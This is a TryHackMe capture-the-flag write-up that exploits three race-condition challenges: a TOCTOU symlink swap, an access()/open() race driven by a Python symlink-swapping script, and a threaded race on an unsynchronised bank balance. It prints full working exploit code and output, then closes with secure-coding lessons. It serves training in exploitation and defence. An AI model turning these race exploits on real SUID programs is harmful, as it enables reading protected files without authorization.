# TryHackMe - Race Conditions Challenge

* **Platform:** TryHackMe
* **Room:** Race Conditions Challenge
* **Difficulty:** Easy
* **Tools Used:** SSH, Nmap, GCC, Bash, Python, Netcat

## TL;DR Summary

```text
SSH Access as race
        ↓
Source Code Review
        ↓
Walk: TOCTOU Symlink Swap
        ↓
Run: access() / open() Race
        ↓
Sprint: Unsynchronised Bank Balance
        ↓
Three Flags Recovered
```

Walk, Run and Sprint are independent exercises. Their outcomes are timing-dependent rather than guaranteed on every attempt.

## Enumeration

The room provides an SSH service and three independent SUID challenges. I connected with the credentials supplied by the room.

```bash
export ip=10.10.10.10

nmap -Pn -sC -sV -p- $ip

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH
```

```bash
ssh race@$ip
Password: ****************

id
uid=1000(race) gid=1000(race) groups=1000(race),adm,cdrom,dip,plugdev
```

I listed the three challenge directories and checked the permissions.

```bash
ls -l /home/walk /home/run /home/sprint

/home/walk/anti_flag_reader
-rwsr-sr-x 1 walk walk 16368 anti_flag_reader
-rw------- 1 walk walk    39 flag

/home/run/cat2
-rwsr-sr-x 1 run run 16360 cat2
-rw------- 1 run run    42 flag

/home/sprint/bankingsystem
-rwsr-sr-x 1 sprint sprint 17032 bankingsystem
-rw------- 1 sprint sprint    39 flag
```

Each directory contained the vulnerable binary and its C source code. Reading the source was more useful than guessing the timing.

## Analysis

The three binaries used different race-condition patterns:

* `walk` checked a path, paused for input, and then opened the path again.
* `run` checked access permissions and opened the path after a short delay.
* `sprint` used a shared money variable from multiple threads without a mutex.

The flag files were not readable by the `race` user directly.

```bash
cat /home/walk/flag
cat: /home/walk/flag: Permission denied

cat /home/run/flag
cat: /home/run/flag: Permission denied

cat /home/sprint/flag
cat: /home/sprint/flag: Permission denied
```

## Exploitation

### Walk - TOCTOU Symlink Race

The `anti_flag_reader` program rejected a path containing the word `flag` and rejected paths that were symlinks during its initial check. It then waited for Enter before calling `open()`.

That created a time-of-check to time-of-use gap. I supplied a harmless filename, waited until the checks completed, and replaced the file with a symlink to the protected flag.

```bash
cd /home/race

printf 'benign file\n' > t

(
    sleep 2
    printf '\n'
) | /home/walk/anti_flag_reader t &

sleep 1
rm -f t
ln -s /home/walk/flag t
wait

Checking if 'flag' is in the provided file path...
Checking if the file is a symlink...
<Press Enter to continue>
This file can't possibly be the flag. I'll print it out for you:
********************************
```

The binary validated the original regular file but opened the changed symlink. The first flag was therefore disclosed with the privileges of the SUID owner.

### Run - access() and open() Race

The `cat2` source checked the file with `access()`, slept for a short period, and then called `open()`. The check used the real user ID, while the SUID process opened the file with the effective `run` identity.

I continuously replaced one path with a readable file and a symlink to `/home/run/flag`. `os.replace()` made each swap atomic.

```bash
cd /home/race

cat > run_exploit.py <<'PY'
import os
import subprocess
import threading
import time

target = "/home/race/t2"
stop = threading.Event()

def swap():
    while not stop.is_set():
        with open("/home/race/benign", "w") as f:
            f.write("x")
        os.replace("/home/race/benign", target)
        try:
            os.unlink("/home/race/link")
        except FileNotFoundError:
            pass
        os.symlink("/home/run/flag", "/home/race/link")
        os.replace("/home/race/link", target)

threading.Thread(target=swap, daemon=True).start()

for _ in range(200):
    result = subprocess.run(
        ["/home/run/cat2", target],
        capture_output=True,
        text=True
    )
    if "THM{" in result.stdout:
        print(result.stdout)
        break

stop.set()
PY

python3 run_exploit.py

Welcome to cat2!
Checking the user's security context...
Context has been checked, proceeding!
The user has access, outputting file...
********************************
```

The vulnerability was caused by checking one file object and using another file object later. The short delay did not make the check safe.

### Sprint - Unsynchronised Bank Balance

The `bankingsystem` binary listened on localhost port 1337. A connection containing `deposit` increased a global balance, while `purchase flag` returned the flag when the balance reached the required amount.

The balance was shared between threads without a lock and was reset by each handler. Sequential requests were not enough.

```bash
printf 'deposit\n' | nc -q 1 127.0.0.1 1337

Current balance: 10000

printf 'purchase flag\n' | nc -q 1 127.0.0.1 1337

Sorry, you don't have enough money to purchase the flag
Current balance: 0
```

I used concurrent connections so multiple deposits and purchases could overlap before the balance reset.

```bash
cat > sprint_exploit.py <<'PY'
import socket
import threading

host = "127.0.0.1"
port = 1337
responses = []
lock = threading.Lock()

def request(message):
    try:
        with socket.create_connection((host, port), timeout=2) as sock:
            sock.sendall((message + "\n").encode())
            data = sock.recv(4096).decode(errors="ignore")
            with lock:
                responses.append(data)
    except OSError:
        pass

threads = []

for _ in range(24):
    t = threading.Thread(target=request, args=("deposit",))
    t.start()
    threads.append(t)

for _ in range(16):
    t = threading.Thread(target=request, args=("purchase flag",))
    t.start()
    threads.append(t)

for t in threads:
    t.join()

for response in responses:
    if response:
        print(response)
PY

python3 sprint_exploit.py

Current balance: 10000
Current balance: 20000
********************************
```

One purchase request observed enough money before another thread reset or changed the shared balance. The SUID process returned the third flag.

## What We Learned

* A race condition occurs when security-sensitive operations depend on timing or shared state.
* TOCTOU vulnerabilities appear when a program checks a pathname and later uses the same pathname again.
* Symlink swaps can bypass path validation when the file is opened after the validation step.
* `access()` followed by `open()` is unsafe because the checked object may not be the object that is opened.
* Atomic rename operations are useful when testing file-system races.
* Shared variables in threaded programs must be protected with mutexes or another synchronization mechanism.
* Secure code should open the object first, validate the resulting file descriptor, and synchronize shared state.
